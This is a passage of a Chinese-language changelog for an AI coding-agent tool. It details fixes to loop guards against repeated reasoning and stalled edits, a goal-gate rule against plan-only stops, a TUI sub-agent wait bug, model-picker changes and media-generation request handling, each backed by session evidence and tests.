**证据**：守卫清单与逐条去留判定见 `docs/repeat-reasoning-governance.md` §9
（含保留表、移除表、回归表与边界）。参考实现：`D:\develop\pi`
（`packages/*/src/loop`，无重复治理）、`D:\develop\sinocode-ref\deepseek-harness`
（`packages/guard/repeat-tool-reminder` 阈值梯度 `[3,5,8]` 后静默）。

**移除/降级**：

1. **四处守卫旁白黄字 Warning**：mutation-stall Advise、低产出分级提示、
   reasoning-volume、重复工具自纠偏——提示本身仍进模型历史（有实际约束力），
   但不再弹给用户；日志改 `info!`。硬停路径的 `Warning + Error` 保持不变。
2. **整个 reasoning-volume 子系统**：`reasoning_volume_since_progress` /
   `reasoning_volume_exceeds` / `build_reasoning_volume_reminder` /
   `REASONING_VOLUME_*` 常量 / `reasoning_volume_advisory_sent` 字段全部删除。
   它单 run 只注入一次，却要写历史中段，性价比最低。
3. **整个 adaptive 进度检查提示**：`adaptive_stall_nudge_should_fire` /
   `build_progress_check_nudge` / `adaptive_nudge_done` / `adaptive_nudge_count`
   删除。它与纯思考提醒、低产出分级、无正文硬停四层重复。
   `is_agent_hint` 仍识别旧会话里的 `进度检查：` 前缀，历史会话恢复后仍按
   「非轮次边界」处理。
4. **重复读取提示**：不再在工具结果正文前拼接「重复读取提示」。它直接改写
   `tool_result` 字节、破坏该点之后的前缀缓存，且与 `step_decide` 的只读
   churn 提示重复。`read_window_state` / `mutation_epoch` / `parse_read_range` /
   `ranges_overlap_half` 一并删除。

**保留**（确定必要）：纯思考 4..12 静默递进 + 13 轮硬停、只读 churn 静默提示、
低产出分阶段静默提示 + 硬停、重复工具静默自纠偏（3 次封顶）、首次写操作停滞
提示 + 两倍阈值硬停、所有硬停 Error 及说明性 Warning、模型切换/无模型/路由
回退 Warning（v1.0.536 明确要求）、自动重试/工具名归一/去重/压缩状态提示、
`dynamic_parts` 动态后缀里的并行子代理与自主循环提示（不破坏前缀缓存）。

**验证**：`cargo test -p sinocode-core --lib agent::` 695 passed / 0 failed；
新增 `repeated_overlapping_read_no_longer_rewrites_result`；原重复工具自纠偏
测试改为断言「提示仍进模型历史、配额仍封顶、不再发 Warning」；
`check-wiring.ps1` 契约 `readonly-probe-low-output` / `mutation-stall-guard`
仍通过。

### 修复：子代理批次回填丢失 call_id，TUI 永久卡在「等待子代理返回结果」

**证据**：会话 `session_202612060840258490000`（TUI，项目 `D:\abc\LightPhp`）。
08:42 主代理派出 4 个只读子代理审计；批次完成后主代理继续改写/验证，
09:00:33 输出收尾报告并落盘（`status=Completed`、usage 最后一条 09:00:33）。
此后进程（PID 45160）仍有定时泵心跳（09:28），但：
无任何 TCP 连接、无子进程、无新 provider 请求、会话文件不再更新，
界面却停在 `AppStatus::WaitingAsync`，用户新消息全部入队。

**根因**：core 的 `AgentStreamEvent::ToolExecuted` 从不携带 `call_id`。
派发占位阶段 TUI 按 FIFO 消费掉 `ToolCallStarted`；批次真正完成时
`apply_async_completion` 再发 `ToolExecuted(async_pending=false)`，此时
FIFO 已空 → 适配层只能给出 `call_id=""`（`tui/engine_adapter.rs` 旧测试注释
原文即「队列已空 → call_id 为空串」）。v1.0.632 新增的 `async_inflight`
在飞清单因此永不消费：`InferenceComplete` 判定 `was_inflight=true`，
不收尾、`is_generating` 保持 true、状态一直 `WaitingAsync`，新消息全部排队。
`submit_message` 的 panic 自愈分支又位于排队判断之后，永远走不到。

**修复**：

- **事件契约**：`ToolExecuted` 增加可选 `call_id`，异步回填、占位、run_single
  四条生产路径全部带上；TUI/Server 适配器优先用事件 id（按 id 移除 FIFO 条目），
  无 id 的旧事件源仍回退 FIFO。
- **TUI 兜底**：`MessagesSynced`（引擎轮次已收口）到达时若仍有在飞条目，
  视为完成事件丢失——强制清空并定格本轮；`stop_generation` 同步清空。
- **自愈顺序**：`submit_message` 先检查上一轮 `JoinHandle` 是否已结束再判排队，
  引擎已结束但 `is_generating` 未复位时强制重置（含在飞清单），
  不再被「先排队」分支挡住。

**验证**：新增 `turn_end_clears_stale_async_inflight_and_unblocks_input`、
`tool_executed_call_id_does_not_consume_unrelated_fifo_entry`、
`tool_executed_call_id_beats_empty_fifo`（server）；原
`tool_executed_splits_async_placeholder_from_backfill` 改为断言回填带真实 id。

## [1.0.632] — 2026-12-06

### 修复：弱模型切换后的守卫误伤收敛

**证据**：会话 `session_202612052359410970000`（2026-12-06 00:01–00:09，任务：
TUI 隐藏内部调度提示）。弱模型 `dots3/dots3-note-prev` 连续 16 轮只读搜索
（结果多为 23–50 字符的 "no matches"）→ 低产出守卫按 8/12/16 逐级提示并自动
切到 `agnes-3.0-flash`（00:02:42），新模型 7 分钟内完成修复。但切换后出现三类
**误伤**：

1. 新模型连续 8 轮各读到 1k–9k 字符真实源码，仍被判「无实质产出」注入第 1 阶段
   收敛提示（00:02:53）。
2. 轮询后台编译日志 `.sinocode/background/bg-1.log` 第 3 次即被「相同参数连续
   重复」自纠偏提示打断（00:08）。
3. 低产出/进度提示在推理后、工具执行前注入，消息顺序变成
   `assistant(tool_calls) → system → tool`；历史修复的严格顺序检查把真实结果当
   「孤立」删除，再从 `tool_result_store` 恢复，历史里反复出现
   「结果曾被历史修复误删」。

**修复**：

- **低产出改为「重复探索」判定**：只有「本轮出现新调查目标（新文件/新查询/新命令族）
  **且** 上一轮工具结果带回了新信息（非空、非 `no matches`、非重复占位）」才暂停累计；
  重复目标或空结果仍计数。只暂停、不归零，持续空转仍会推过 16 轮阈值并换模型
  （`readonly_call_target` + `recent_tool_results_are_informative`）。大型项目的
  有效多轮探索不再因「没写正文/文件小」被 8/12 轮提示打断。
- **后台日志轮询豁免**：`read_file` 读 `.sinocode/background/*.log` 不再计入
  「重复读取提示」（`impl_finalize`），也不再触发 agent 级 doom_loop / churn /
  重复工具自纠偏（`step_decide`）；混合批次（日志 + 源码）不豁免，避免只读循环
  借日志逃逸。
- **历史修复改为移动而非删除**：推理前先把夹在 `tool_calls` 与 `tool_result`
  之间的 system 提示移到结果之后，并让 `system` 不再中断配对窗口；真实工具结果
  不再被删后重建。恢复文案改为「已从本地完整结果存储补齐」，不再暗示曾被误删。

**验证**：新增 `test_recent_tool_results_are_informative`、
`test_readonly_call_target_normalizes_repeated_exploration`、
`test_is_background_log_path`（含 `is_background_log_poll` 混合批次）、
`test_repair_moves_system_note_after_tool_result`；`low_output` / `readonly_churn`
/ `doom_loop` / `repeat_tool` 既有用例全绿；`cargo test --workspace --lib --bins`
全通过。

### 修复：TUI 空输入按 Ctrl+Enter / Ctrl+X → Ctrl+S 没反应（排队指令未升级为插话）

**现象**：生成中把指令按 Enter 排队后，输入框被清空；此时按 Ctrl+Enter（以及
备选和弦 Ctrl+X → Ctrl+S）毫无反应，排队指令只能干等本轮结束。输入框标题
「排队 N 条…按 Ctrl+Enter 立即以插话形式发送」给了明确承诺却兑现不了。

**根因**：`tui.rs::interject_message` 只读取 `self.input`，`text.is_empty()`
时直接 `return`。排队后输入已清空，两个快捷键都走进这个早退分支；队头那条
一直躺在 `follow_ups` 里，没有任何路径把它转成 soft_interrupt。调度层还各自
重复了一遍 `is_generating` 判断，空闲 + 空输入会闪「已按普通消息发送」却什么
也没发。

**修复**：

- 空输入且正在生成时，把 `follow_ups` 队头那条「升级」为插话：摘出队头、
  写进 core 的 soft_interrupt 队列、本端回显原话并提示注入点；其余排队条目
  顺序不变，本轮结束后不会重复发送。
- 有输入时行为不变（键入内容优先于排队）；空闲时不摘队列，由 `drain_follow_up`
  收口；无 `session_id` 时排队原样保留；斜杠 / `!` 本地命令留在队列按命令执行，
  不当聊天文本喂给模型。
- Ctrl+Enter 与 Ctrl+X → Ctrl+S 两条分发统一收口到 `interject_message`，消除
  「空闲空输入闪发送成功」的假提示。
- 输入框标题与 `/hotkeys` 文案同步为「空输入时注入排队最早一条」。

**验证**：新增 6 项 TUI 回归——队头升级（主键 / 和弦各一）、键入优先、空闲不摘
队列、命令类不插话、无会话标识留队；既有用例 `ctrl_enter_interjects_while_generating`
/ `interject_chord_enqueues_soft_interrupt_while_generating` 保持通过。

## [1.0.631] — 2026-12-05

### 修复：任务已明确要求落盘，模型 40 分钟只读空转（三重重卫被同时绕过）

**证据**：会话 `session_202612052124235790003`（21:26–22:06，任务：TUI 子代理
等待提示应改为输出文案）。62 次请求、2,987,094 prompt tokens、166,076
completion tokens、621,706 字符内部推理；search_files 50 次、read_file 68 次
（同一 `tui.rs` 重读 38 次），**edit_file / run_command 均为 0**。22:06 换
`agnes-3.0-flash` 后 22:07 首次 `edit_file`，22:13 完成。

**根因**（三条守卫各自失效，叠加成完全不干预）：

1. 用户 `~/.sinocode/config.toml` 持久化着旧默认 `max_low_output_iterations = 64`
   （v1.0.352–v1.0.602）。serde `default` 只对缺失键生效，v1.0.603 起的新默认
   16 无法覆盖显式旧值；该会话 61 个助手轮永远够不到 64，按 16 会在 21:29 触发。
2. `todo_write`（`RiskLevel::Low`）同时被低产出判定与推理量累计当作「进展」，
   模型 21:55 一次 `todo_write` 同时清零两条守卫，随后继续只读 20 多轮。
3. 任何成功只读工具都会刷新 `last_wall_content_instant`，「读文件 → 思考 →
   再读文件」因此永远不触发 `no_content_wall_clock_timeout_secs`。

**修复**：

- **配置迁移**：`AgentLoopConfig::migrate_legacy_low_output_threshold` 仅在值
  **恰好为 64** 时按当前默认 16 生效（32/8 等显式选择保留）；`from_merged_value`
  与 `load_from_file` 两条加载路径都执行并告警，只改内存、不改写用户文件。
- **首次写操作墙钟守卫**：新增 `AgentLoopConfig::no_mutation_stall_secs`
  （默认 600s，0=禁用，上限 3600s）。用户根目标有写意图、非 plan mode、非
  解释型、且不是纯验证任务时，自本轮起若一直没有**成功写操作**：达到 1 倍
  阈值注入一次 system 收敛提示 + Warning；达到 2 倍阈值先
  `try_model_recovery`，无备用模型则止损。成功只读工具不刷新；>60s 长工具
  执行与后台任务在飞期间暂停计时；异步子代理完成的写操作同样计入；出现首次
  成功 `MUTATING_TOOL_NAMES` 后本次 run 内关闭；`Executing` /
  `WaitingApproval` 期间不检查，避免打断待执行/待批准的写操作。
- **`todo_write` 不再视为进展**：低产出轮与推理量累计都只认
  `MUTATING_TOOL_NAMES`；计划动作只有在后续真正落笔时才算推进。
- **验证型目标的写后续判定收紧**：`is_verification_task` 时要求「然后/并/再…」
  连词后的同一分句含具体写动作且不是疑问/复核句。「检查问题出在哪里，然后修复」
  仍启用守卫；「请检查并确认当前实现是否有问题」按纯验证排除；补齐「修复」
  目标词与「应该是输出」「应改为」等 bug 报告式写意图。

**验证**：`cargo test -p sinocode-core --lib`（2689 通过，含新增
`test_mutation_stall_action_escalates`、`test_verification_has_write_followup`、
`test_legacy_low_output_threshold_migrates_on_load` 等）；`cargo clippy
-p sinocode-core --all-targets -- -D warnings` 通过；`check-wiring.ps1` 新增
`mutation-stall-guard` 契约（heuristics 定义 + run_loop 真实调用）。

### 修复：TUI 在子代理派发瞬间误显「已完成」，等待期无提示

**根因**：core 对异步工具（`run_subagents_parallel` / 后台命令）先发
`ToolExecuted { async_pending: true }` 占位，TUI 把它当成真实完成，将卡片标记
完成并提前定格本轮「已完成」摘要。

**修复**：占位改发 `AppEvent::AsyncToolDispatched`，卡片保持进行中并登记
`async_inflight`；真实结果回填（`async_pending=false`）才发 `ToolCallResult`
并收口本轮。状态栏/`/status` 显示「等待子代理返回结果…」，全部回填后才离开
`WaitingAsync`。

### 改进：TUI Ctrl+Enter 成为插话主键

生成中按 Ctrl+Enter 立即以插话形式注入运行中任务（空闲时等价普通发送）；
Ctrl+S / 裸 Enter 仍是发送，Ctrl+X → Ctrl+S 和弦保留为备选。

### 修复：GUI 匿名更新兜底在「已装最新版」时误报未找到更新

**根因**：`fetch_releases_via_atom` 预先把候选 tag 过滤成「比当前版本新」，
已装最新版时列表为空，随后报 `No valid releases found`，而不是正常返回
`update_available=false`。

**修复**：兜底候选改为 `tags.atom` 降序前 10 个，不再预先按新旧过滤，交给
`pick_latest_installable_release` 选出本平台最高可安装版本；空列表错误文案
改为可操作的中文说明。

## [1.0.630] — 2026-12-05

### 修复：TUI 思考内容流式结束后即消失，只剩工具卡片

**根因**（三处叠加，缺一处都表现为「思考留不下来」）：

1. `tui.rs` 的 `AppEvent::StreamToken` 在首个非空正文 token 到达时清空
   `current_thinking`——思考阶段一结束（模型开始写正文）缓冲就没了。
2. `AppEvent::StreamDone` / `InferenceComplete` 同样无条件清空缓冲，且组装
   assistant 消息时用 `ChatMessage::assistant(...)`，**从未把思考写进
   `reasoning_content`**。于是思考只存在于流式尾部那几帧。
3. `tui/chat_doc.rs::push_message_rows` 的 assistant 分支只渲染 `msg.content`，
   即使 core（`agent/step_infer.rs` 已把 `last_inference_reasoning` 落到
   assistant 消息）经 `MessagesSynced` 回灌了权威历史，TUI 也不显示。

**修复**：

- 正文 token 不再清思考区；思考与正文在尾部本就分段渲染，同时可见是正确形态。
- `StreamDone` 与 `InferenceComplete` 改为 `std::mem::take` 取走思考并写入新
  assistant 消息的 `reasoning_content`（非空才写），既保证 `MessagesSynced`
  之前界面不丢，也让 TUI 自己持久化的历史带上思考。
- `chat_doc` 新增 `push_reasoning_rows`：历史 assistant 消息的思考以
  「🧠 思考」标题 + 暗色斜体渲染，逐行限 600 字符（与流式尾部同口径）。不跟随
  `general.reasoning_preview_len`——那是 GUI 的折叠预览配置，TUI 没有展开交互，
  按它折叠等于再次看不到。
- `App::message_sig` 的字节摘要并入 `reasoning_content` 长度（`reasoning_len`）：
  思考只改该字段、不改正文长度，漏掉会让「同一条消息先无思考、后有思考」的
  替换命中旧签名，思考行永远画不出来。

**验证**：`cargo test -p sinocode-cli`（660 通过，含新增
`stream_done_persists_thinking_into_message`、`synced_history_reasoning_is_rendered`）。

### 修复：生图 / 视频「测试连接能过、真实生成失败」与错误信息不可用

**根因**（四处不一致）：

1. `test_media_model` 自己拼请求体，生图提示词写死 `1x1`，视频也复用生图端点与提示词——
   测试通过不代表 `spawn_image` / `spawn_video` 的请求成立。
2. `resolve_api_key` 遇到任一非法环境变量名直接报错，明文密钥池里有可用 key 也生成不了；
   无 key 时仍发空的 `Authorization: Bearer `，供应商回 401 却看不出原因。
3. `MediaToolConfig::from_config` 以 provider 原始大小写建凭据索引；槽位 `base_url`
   留空时不继承 provider 的 base_url，运行期报「未配置」。
4. 保存 `image_model` / `video_model` 后只依赖异步文件 watcher 重注册工具，保存后
   立刻发起对话仍拿着旧端点/旧密钥。

**修复**：

- `media_generation::build_request_body` 统一构造请求体，真实生成与「测试连接」共用；
  `extra_body` 在两条路径上都是最后合并、可覆盖默认字段。
- 新增 `missing_param_hint`：供应商返回 400 且指明必填字段（`data.param` /
  `error.param` / `message` 中的 `<name> is required`）时，在错误信息末尾提示
  「请在额外请求体补充 `<name>`」；该字段不硬编码进默认请求体。
- `resolve_api_key` 改为跳过非法环境变量名而非中止并返回 `Option`；无 key 时不发空
  `Bearer`，401/403 时提示检查对应提供商的密钥配置。
- `MediaToolConfig::from_config` 按小写 provider 名建索引，槽位 `base_url` 为空时继承
  provider 的 base_url；`resolve_provider` 不再在槽位未指定 provider 时借用列表第一个。
- GUI 保存媒体槽位后立即 `refresh_media_tools` 重注册；超时输入非法值归零，视频
  `extra_body` 占位符改为 `{"mode":"std"}`，并补一条必填字段填写提示。

**验证**：`cargo test -p sinocode-core --lib media`（14 通过，含
`missing_param_hint_reads_vendor_shapes`、
`from_config_normalizes_provider_slot_and_inherits_base_url`）；
`cargo check -p sinocode-gui --all-targets` 与
`cargo clippy -p sinocode-core -p sinocode-gui --all-targets` 零告警，
`npm run typecheck` 通过。

## [1.0.629] — 2026-12-05

### 修复：低产出收敛提示不再打断执行，并消除长配置下的干预空窗

**根因**：2026-12-05 11:50 会话（TUI `/model` 跨 Provider 选择，`max_low_output_iterations=64`）
中，模型在 16 轮只读探索后于 11:54 收到第 1 阶段收敛提示。提示内容为
「本轮不要修改文件——先把结论和决定讲清楚，下一步再按决定行动」，与同一请求里的
「任务进行中，继续推进」提醒直接冲突。模型随后用一整轮 **14204 字符**反复权衡这
两条指令，之后又继续只读探索 16 轮才在 11:58 开始写文件——整段推理累计约 14.2 万
字符，其中同一套路由/`fork_router` 设计被重复推导 6 次以上。

**证据**：会话 `session_202612051139187270000` 的 `events[313]` 为该 Warning，
`IterationProgress.current=16` 紧随其后；下一轮 assistant 的 `reasoning_content`
明确写道 “The host message explicitly says don't modify this turn. Hmm — conflicting”。
旧口径 stage-0 在 16 轮、stage-1 在 `3/4=48` 轮，16→48 之间 32 轮零干预；
模型实际在第 32 轮左右才开始 `edit_file`。

**修复**：

- `build_low_output_nudge` stage 0：移除「本轮不要修改文件」，改为要求
  「①结论+证据（file:line）②明确决定 ③用 `todo_write` 把 1–3 项改动落成清单，
  并在**同一轮内**开始 `edit_file`/`write_file`」，同时声明「不是用户的新任务」。
  `todo_write` 会被低产出判定视为实质产出，计数随即归零，也避免后续每轮重新推导。
- `low_output_nudge_checkpoint`：stage-0 仍为 `min(max/2, 16)`；stage n≥1 改为
  按 `gap = max(stage0/2, 2)` 固定步长递进（`max=64` → 16/24/32/40/48/56），
  直至硬停阈值，消除旧 `3/4` 口径造成的大段零干预空窗。默认 `max=16` 的
  8/12 行为不变。
- 用户可见 Warning 文案同步为「要求先给结论与决策，并立即按决策执行」。

**验证**：`cargo test -p sinocode-core --lib agent::tests::part1`（含新增
`max=64 → 16/24/32/…/56` 与「stage 0 不得再出现『本轮不要修改文件』」断言）。

### 改造：重复推理治理对齐 ZCode / DSH / Pi

**对标结论**（源码与设计文档实读）：

- **Pi**（`D:\develop\pi\packages\agent`、`coding-agent`）：agent loop 只有
  `beforeToolCall`/`afterToolCall` 钩子与 steering/followUp 队列，**没有**重复调用或
  停滞守卫；重复治理完全交给宿主/用户。属于最小内核，无可移植的自动守卫。
- **ZCode**（`apps/zcode-cli/docs/design/v2/loop/model-anomaly-fallbacks.md`、
  `runtime/helpers/model-anomaly.ts`、`runtime/methods/turn-tool-warnings.ts`）：
  明确「tool call 数量不设硬上限」，重复治理是 **advisory**——按
  `toolName + stableJson(input)` 连续计数，默认阈值 3，首次跨过阈值才注入
  `<system-reminder>`，`maxBudgetWarningsPerTurn`（默认 3）封顶；新用户输入或新 turn
  重置 streak；事件分类 `repeated_tool_call`，**不禁用工具、不结束 turn**。
- **DSH**（`packages/guard/repeat-tool-reminder`）：同一思路的可组合插件，
  阈值 `[3,5,8]` 梯度、跨过最高阈值后静默；提示文案要求「用已有结果换下一步、
  说明阻碍或询问用户」；另有 `todo-reminder` 按固定步长把未完成任务清单重投影回
  `<system-reminder>`，直接减少「每轮重新推导计划」。

**本项目已有且强于对标项**（不重复立项）：执行器 `check_doom_loop` 已做
「输出指纹变化 / 主动轮询间隔 / 后台进程日志轮询」三重进展豁免，避免把合法轮询误杀；
Agent 层另有只读 churn（不同 offset 聚合到同一目标）、重复读区间提示与低产出硬停，
这些是三个对标项目都不具备的。

**本次补齐的两个真实缺口**：

- **重复调用缺少模型可见信号**：Agent 层 doom_loop 在 `full` 权限下静默
  `clear()` 后继续，非全权模式也只弹用户权限框，模型本身拿不到「你在原样重复」。
  新增 `build_repeat_tool_reminder` 三档递进提示（用已有结果 / 换明确不同的下一步 /
  说明阻碍收尾），在权限判定前注入 system 消息并发送 Warning 事件；
  `MAX_REPEAT_TOOL_ADVISORIES=3` 封顶（对齐 ZCode `maxBudgetWarningsPerTurn` 与
  DSH 跨最高阈值静默），`run_turn` 开始归零（对齐「新用户输入重置 streak」）。
  原有权限/硬停逻辑不变，不削弱审批与安全边界。
- **收敛提示缺少计划锚点**：新增 `build_task_plan_anchor`，当 `todo_write` 已有清单时，
  把前 12 项与真实状态（`[x]/[>]/[ ]`）附在低产出收敛提示尾部，并要求
  「直接按未完成项执行，不要重新规划」（对齐 DSH `todo-reminder`）。

**接线与回归**：`heuristics.rs` 纯函数 → 两个生产调用点：
① `step_decide.rs` 的 `full` 权限自动批准分支（全权模式不走 WaitingApproval，
这是唯一注入时机）；② `run_loop.rs` 的 `pending_doom_loop` WaitingApproval 分支
（执行器在第三次相同调用即拒绝，这是普通权限下的真实主路径，提示在等待用户
审批前送达）；计数均由 `repeat_tool_advisory_count` 承担。`run_loop.rs` 的低产出
提示另接 `build_task_plan_anchor`。新增四条回归：
`test_repeat_tool_advisory_reaches_model_in_full_permission_mode`（全权模式
13 次相同调用只注入 3 条，验证模型可见与配额封顶）、
`test_repeat_tool_advisory_reaches_model_on_executor_doom_path`（保留执行器
阈值 3，第 3 次拒绝进入 WaitingApproval，预置一次批准后仍必须先注入提示）、
`test_low_output_nudge_includes_task_plan_anchor`（todo_write 后 4 轮只读触发
stage-0，提示必须携带清单）及两个纯函数单测。验证：
`cargo check/clippy -p sinocode-core --all-targets` 零告警；
`cargo test -p sinocode-core --lib` 2674 passed；
`pwsh ./scripts/check-wiring.ps1` 156 条契约 0 失败；`cargo metadata --locked` 通过。
完整对照、取舍与未采用项见 `docs/repeat-reasoning-governance.md`。

### 再治理：只读工具轮累计推理量守卫（跨轮重复推导）

**二次复盘结论**：上一轮修复解决了「提示自相矛盾」和「重复调用无模型可见信号」，
但该会话真正的成本大头不在提示文案，而在**带工具调用的轮次里跨轮重推同一方案**。
旧守卫全部漏过这一形态：纯思考守卫只看「无工具调用」轮；重复调用守卫按
`toolName + 参数` 判同，而这次每轮换一个文件/区间读取，签名各不相同；低产出守卫
只按轮数给定性提示，没有把「已经烧掉多少推理」告诉模型。

**证据**（`session_202612051139187270000`，128 条消息 / 998 事件 / 53 次推理）：

- 全会话内部推理 **145,293 字符**，模型可见正文仅 **1,921 字符**（约 76:1）；
  首次 `edit_file` 出现在 msg78（11:58:02），此前 29 个工具轮已累计
  **111,814 字符推理（77%）**。
- msg45–71 连续 7 个只读工具轮各输出 5,146–23,509 字符推理，合计 **85,602 字符
  （59%）**，内容反复重推同一套「重绑 provider / 限定名路由」设计；其中 4 轮
  零可见正文、合计 17,171 completion tokens，占全会话 50,993 的 **33.7%**。
- prompt tokens 从 11,811 涨到 121,554，全会话 **4,110,707**（cache read 3,812,800）。
- 另发现注入型系统消息会打断一次 prompt cache：11:54:12 注入收敛提示后，下一轮
  51,856 prompt 中仅 29,952 命中缓存，约 2.2 万 token 重新计费——提示不是零成本，
  因此本守卫按 run 只注入一次，且避开与 stage-0 收敛提示同轮叠加。

**实现**：

- `heuristics.rs:1816 reasoning_volume_since_progress`：从尾部向前累计
  「带工具调用、无可见正文」的 assistant 消息推理字符与轮数，遇到用户消息、
  `edit_file`/`write_file`/`delete_file`/`move_file`、`todo_write` 或可见正文即停；
  `REASONING_VOLUME_ADVISORY_CHARS = 32_000`、`REASONING_VOLUME_MIN_ROUNDS = 4`
  （`heuristics.rs:1800`）。单轮过度分析仍由纯思考守卫负责，避免两套阈值重叠。
- `step_decide.rs:487`：只读 churn 未触发、非 plan mode、且本 run 未提示过时，
  注入 `build_reasoning_volume_reminder`（要求停止重推已排除选项，立即
  `todo_write` + 写文件，或直接给结论与阻碍），并发一条用户可见 Warning。
- `reasoning_volume_advisory_sent` 在 `run_loop.rs:597` 每次 run 开始归零
  （对齐「新用户输入重置」）；advisory **不结束 turn、不禁用工具、不改权限/硬停**。
- 阈值 32k 是按该会话校准的：msg45 之后累计 30.2k，若阈值 ≤30k 会与 11:54 的
  stage-0 收敛提示同轮叠加；32k 在 msg50 后触发，正好在 16k / 23.5k 两轮之前。

**回归**：`test_reasoning_volume_since_progress_stops_at_progress`（纯函数：4 轮
>8k 触发；`todo_write`、写文件、可见正文、跨用户消息均清零）与
`test_reasoning_volume_advisory_reaches_model`（4 个只读轮各带 ~9k 推理，断言模型
收到且只收到 1 条含「个只读工具轮已累计输出约」的 system 消息）。验证：
`cargo clippy -p sinocode-core --all-targets -- -D warnings` 零告警；
`cargo test -p sinocode-core --lib` **2676 passed**；`check-wiring.ps1` 156 条契约
0 失败；`cargo metadata --locked` 通过。完整复盘见
`docs/repeat-reasoning-governance.md` §5。

### 三次复盘：13:18 会话停在「方案」上——Goal Gate 补确定性执行兜底

**证据**（`session_202612051312264290001`，任务为「会话标题改由后端统一生成」）：

- 首轮（13:18:47–13:21）共 **16 轮迭代 / 29 次工具调用**，全部为只读探索；
  输入 549,271 / 输出 8,630 tokens。13:19:46 触发低产出第 1 阶段收敛提示。
- 第 16 次推理产出 **9,045 字符内部推理 + 1,579 字符正文**，无工具调用，正文以
  「## 结论（基于已读代码，未改动文件）」开头、以「决定 **立即修改**（下一步执行）」
  结束，turn 直接完成——**任务没有落地就停下**。
- 该轮 `reasoning_content` 明确写道：“the system reminder says this round: don't
  modify files — first explain conclusion and decision, next round act. … So I need
  to write a concise conclusion with evidence file:line … and state decision to modify.”
  与上一节 stage-0 矛盾文案同源；本次运行的是旧构建，修复尚未生效。
- 用户被迫于 13:22:23 再发「好的，按计划落实」，第二轮 13:32:20 才完成。
  全会话 prompt **4,461,621**（cache read 4,118,528）/ completion **58,467**，
  13:29:16 还发生一次 `messages_before=46, messages_after=0, summary=null` 的压缩。
- 既有 Goal Gate 为何放行：调用过工具（规则 7 不适用）；正文是带标题/列表的
  结构化总结，`looks_structured_summary` 让规则 7.6 通过；未使用 todo（规则 7.8
  不适用）——三条都不覆盖「本轮一次文件都没改，却说要下一步再改」。

**实现（规则 3.7，`goal_gate.rs`）**：收尾时若同时满足

1. `!task_mutation_observed`——本轮没有任何 `MUTATING_TOOL_NAMES` 成功落盘
   （该标记在 `impl_finalize.rs:620` 成功分支置位、`run_loop.rs:675` 每轮归零）；
2. `goal_has_write_intent(effective_task_goal)`——目标含修改/实现/修复/重构等
   强写动词（有意不复用含「检查/分析」的 `request_needs_tools`）；
3. `looks_like_plan_only_stop(content)`——正文出现「未改动文件 / 仅给出方案 /
   下一步执行 / 先交付结论」等方案式收尾短语；
4. 非 plan mode、正文不含问号（问号 = 在等用户拍板，属正常停点）；

则返回 `NeedsMoreWork`，要求立即 `edit_file`/`write_file` 落地并验证，或明确
解释「为什么无需改动」。`plan_only_stop_blocked` 每 run 只拦一次
（`run_loop.rs` 归零）：模型坚持不改并给出理由时，同样形态第二次放行，避免把
拒绝执行变成新的死循环。该规则是**确定性兜底**，与低产出/推理量/重复调用三条
软提示互补——即使提示文案被旧构建或模型忽略，也不会再让「只给方案」静默收尾。

**回归**：`test_goal_gate_blocks_plan_only_stop_without_mutation`（复刻该轮正文：
首次 `NeedsMoreWork` 且提示含 `edit_file`/`write_file`，第二次 `Completed`）、
`test_goal_gate_allows_plan_only_stop_boundaries`（本轮已成功改文件、或结尾
征询用户意见时均放行）、`test_plan_only_stop_helpers`（写意图/方案短语纯函数
口径）。验证：`cargo check/clippy -p sinocode-core --all-targets` 零告警；
`cargo test -p sinocode-core --lib` **2679 passed**；`check-wiring.ps1` 156 条
契约 0 失败；`cargo metadata --locked` 通过。完整复盘见
`docs/repeat-reasoning-governance.md` §6。

### 改进：TUI `/model` 选择器支持跨 Provider，同名模型可区分

**根因**：选择器候选只取启动时绑定 provider 的 `available_models`，`/model` 无参
文本清单也只展示该 provider 并在 40 条处整体截断。跨 provider 切换必须手动输入
`provider/model`；不同 provider 的同名模型在选择器里无法区分，✔ 还会标错条目。

**修复**：

- 新增 `App::model_picker_candidates`：汇总全部已注册 provider 的
  `available_models ∪ default_model`（provider 按名称排序，模型保持声明顺序），
  候选以 `(provider, model)` 二元组保存。
- 规范化限定名 `provider/model`：`qualified_model` 对已带前缀的模型不重复添加；
  `qualified_current_model` 以 `router.resolve_agent_provider_name()` 解析实际
  绑定 provider，标题栏、选择器 ✔ 与持久化共用同一口径。
- 选择器回车改走 `apply_picked_model(provider, model)` 按限定名切换；每行追加
  `· provider` 标签，同名模型只标中实际选中的那条。
- `/model` 文本清单按 provider 分组（每组最多 20 条，超出提示 `sinocode models`），
  不再整体截断；候选为空时提示可直接 `/model <模型名>` 指定。

**验证**：`cargo test -p sinocode-cli tui`（426 passed，含新增
`model_picker_lists_and_switches_models_across_providers` 及数字选择/越界/ESC
回归）；`check-wiring.ps1` 156 条契约 0 失败。

### 改进：新会话标签即时显示首条消息摘要；AI 概括名可回填默认标签

**根因**：空白标签在用户发出首条消息后仍显示「新对话」，要等后端
`title_from_messages` 生成标题才更新；且默认标签在后端首条消息时才获得真实会话
id，`rename-session` 事件（AI 概括名）携带真实 id，旧逻辑按 `s.id === sessionId`
匹配不到 `default` 标签，标题更新被直接丢弃。

**修复**：

- 新增 `gui/src/utils/sessionTitle.ts::deriveSessionTitle`：空白折叠为单空格，
  按显示宽度截断（CJK/全角 2 单位、其余 1 单位，共 40 单位 = 20 汉字或
  40 英文字母），超出补省略号。ChatPanel 发送首条消息时即时更新标签；落盘标题
  仍由后端生成，AI 概括名后续覆盖。
- `ChatPanel` 新增 `defaultTabBackendSessionIdRef`：首条消息返回真实会话 id 后
  记录；`rename-session` 在 `sessions` 中无匹配 id 时回退更新 `default` 标签；
  默认标签关闭/替换后清空映射，避免误匹配。
- `useAgent.sendMessage` 返回后端会话 id（含 slash 命令分支），供上述映射使用。

**验证**：`npm run typecheck` 通过；`npm run test`（726 passed / 1 skipped，含
`sessionTitle.test.ts` 的中英文截断口径与 `ChatPanel.windowTitle.test.tsx` 的
「首条消息立即换摘要」「rename-session 回填默认标签」用例）。

## [1.0.628] — 2026-12-05

### 修复：自定义编辑器主题启动首帧回退浅色；设置页补充实时预览

**根因**：编辑器主题选择为 `custom` 时，`@monaco-editor/react` 在 `create()` 之后
**立即**调用 `editor.setTheme("sinocode-custom")`，然后才回调 `onMount`；而自定义主题
此前只在 `onMount` 的 `registerCustomTheme` 里 `defineTheme`。Monaco 的 `setTheme` 对
未注册的主题名会回退到内置浅色 `vs`，且此后 `defineTheme` 不会重新应用（当前实际主题名
